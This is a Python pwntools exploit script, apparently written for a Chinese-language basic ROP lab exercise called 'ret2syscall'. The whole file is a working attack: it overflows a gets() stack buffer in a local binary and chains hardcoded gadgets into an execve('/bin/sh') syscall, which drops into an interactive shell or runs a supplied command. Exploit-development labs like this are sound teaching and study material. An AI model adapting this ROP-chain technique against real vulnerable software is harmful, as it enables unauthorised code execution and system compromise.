#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2syscall  (实验 2A 基础 ROP 第 3 题)

防护: NX enabled, 无 canary, 无 PIE, 静态链接。
漏洞: main() 中 gets() 栈溢出。
利用: 程序没有 system(), 也不能执行栈上 shellcode, 但程序内存在 "/bin/sh"。
      用 ROP 拼出 execve("/bin/sh", 0, 0) 系统调用 (int 0x80):
        eax = 0xb, ebx = &"/bin/sh", ecx = 0, edx = 0
      ROP 链依次 pop eax/pop edx,ecx,ebx 后触发 int 0x80。

用法:
    python3 exp.py          # 交互式 shell
    python3 exp.py "id"     # 自动化验证
"""
from pwn import *
import sys

context.log_level = 'error'
context.arch = 'i386'

pop_eax_ret         = 0x080bb196   # pop eax ; ret
pop_edx_ecx_ebx_ret = 0x0806eb90   # pop edx ; pop ecx ; pop ebx ; ret
int_0x80            = 0x08049421   # int 0x80
binsh               = 0x080be408   # 程序内 "/bin/sh" 字符串
offset              = 0x6c + 4     # 112

payload = flat([
    b'A' * offset,
    pop_eax_ret, 0xb,
    pop_edx_ecx_ebx_ret, 0, 0, binsh,
    int_0x80,
])

sh = process('./ret2syscall')
sh.sendline(payload)

if len(sys.argv) > 1:
    sh.sendline(sys.argv[1].encode())
    sh.sendline(b'echo __PWN_DONE__')
    print(sh.recvuntil(b'__PWN_DONE__', timeout=10).decode('latin-1', 'ignore'))
else:
    sh.interactive()
